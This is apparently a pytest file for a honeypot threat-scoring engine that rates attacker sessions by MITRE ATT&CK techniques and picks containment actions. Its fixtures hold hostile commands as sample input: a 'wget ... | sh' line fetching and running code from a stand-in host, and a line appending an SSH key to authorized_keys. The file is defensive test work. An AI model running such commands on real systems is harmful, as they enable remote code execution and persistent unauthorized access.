"""Threat score reflects evidence diversity, not repeated noise."""

from __future__ import annotations

import pytest

from cloudsentinel.containment import CONTAINMENTEngine


def _engine() -> CONTAINMENTEngine:
    return CONTAINMENTEngine(risk_threshold=70, firewall_enabled=False, firewall_dry_run=True)


@pytest.mark.asyncio
async def test_repeated_command_noise_does_not_inflate_score() -> None:
    engine = _engine()
    event = {}
    for _ in range(10):
        event = await engine.process_event(
            "noise",
            {
                "eventid": "cloudsentinel.command.input",
                "src_ip": "1.2.3.4",
                "country_code": "US",
                "input": "id",
                "mitre_techniques": ["T1033"],
            },
        )
    assert event["cloudsentinel_risk_score"] == 5
    assert event["cloudsentinel_containment_action"] == "none"


@pytest.mark.asyncio
async def test_single_high_precomputed_event_is_capped() -> None:
    engine = _engine()
    event = await engine.process_event(
        "single",
        {
            "eventid": "cloudsentinel.command.output",
            "src_ip": "1.2.3.5",
            "country_code": "US",
            "input": "wget http://example.test/x | sh",
            "risk_score": 100,
        },
    )
    assert event["cloudsentinel_risk_score"] == 25
    assert event["cloudsentinel_containment_action"] == "none"


@pytest.mark.asyncio
async def test_two_stage_command_reaches_thirty() -> None:
    engine = _engine()
    event = await engine.process_event(
        "two-stage",
        {
            "eventid": "cloudsentinel.command.output",
            "src_ip": "1.2.3.6",
            "country_code": "US",
            "input": "wget http://example.test/x | sh",
            "mitre_techniques": ["T1105", "T1059.004"],
            "risk_score": 100,
        },
    )
    assert event["cloudsentinel_risk_score"] == 30
    assert event["cloudsentinel_containment_action"] == "none"


@pytest.mark.asyncio
async def test_full_kill_chain_reaches_one_hundred() -> None:
    engine = _engine()
    stages = [
        (["T1105", "T1059.004"], 30),
        (["T1222", "T1496"], 65),
        (["T1003"], 95),
        (["T1098"], 100),
    ]
    event = {}
    for techniques, expected in stages:
        event = await engine.process_event(
            "kill-chain",
            {
                "eventid": "cloudsentinel.command.input",
                "src_ip": "1.2.3.7",
                "country_code": "US",
                "input": "stage",
                "mitre_techniques": techniques,
            },
        )
        assert event["cloudsentinel_risk_score"] == expected
    assert event["cloudsentinel_containment_action"] == "detect_only"


@pytest.mark.asyncio
async def test_brute_force_alone_stays_below_threshold() -> None:
    engine = _engine()
    event = {}
    for _ in range(10):
        event = await engine.process_event(
            "brute",
            {
                "eventid": "cloudsentinel.login.failed",
                "src_ip": "1.2.3.8",
                "country_code": "US",
            },
        )
    assert event["cloudsentinel_risk_score"] == 60
    assert event["cloudsentinel_containment_action"] == "none"

    event = await engine.process_event(
        "brute",
        {
            "eventid": "cloudsentinel.login.success",
            "src_ip": "1.2.3.8",
            "country_code": "US",
        },
    )
    assert event["cloudsentinel_risk_score"] == 78
    assert event["cloudsentinel_containment_action"] == "detect_only"


@pytest.mark.asyncio
async def test_critical_technique_blocks_before_score_threshold() -> None:
    engine = _engine()
    event = await engine.process_event(
        "critical",
        {
            "eventid": "cloudsentinel.command.input",
            "src_ip": "1.2.3.9",
            "country_code": "US",
            "input": "echo ssh-rsa >> ~/.ssh/authorized_keys",
            "mitre_techniques": ["T1098"],
        },
    )
    assert event["cloudsentinel_risk_score"] == 30
    assert event["cloudsentinel_containment_action"] == "detect_only"


@pytest.mark.asyncio
async def test_geo_bonus_is_applied_once() -> None:
    engine = _engine()
    first = await engine.process_event(
        "geo",
        {
            "eventid": "cloudsentinel.command.input",
            "src_ip": "1.2.3.10",
            "country_code": "RU",
            "mitre_techniques": ["T1033"],
        },
    )
    second = await engine.process_event(
        "geo",
        {
            "eventid": "cloudsentinel.command.input",
            "src_ip": "1.2.3.10",
            "country_code": "RU",
            "mitre_techniques": ["T1082"],
        },
    )
    assert first["cloudsentinel_risk_score"] == 15
    assert second["cloudsentinel_risk_score"] == 20


@pytest.mark.asyncio
async def test_event_score_is_capped() -> None:
    engine = _engine()
    event = await engine.process_event(
        "cap",
        {
            "eventid": "cloudsentinel.command.input",
            "src_ip": "1.2.3.11",
            "country_code": "US",
            "input": "everything",
            "mitre_techniques": [
                "T1105",
                "T1059.004",
                "T1222",
                "T1496",
                "T1098",
                "T1486",
            ],
        },
    )
    assert event["cloudsentinel_risk_score"] == 40
    assert event["cloudsentinel_containment_action"] == "detect_only"
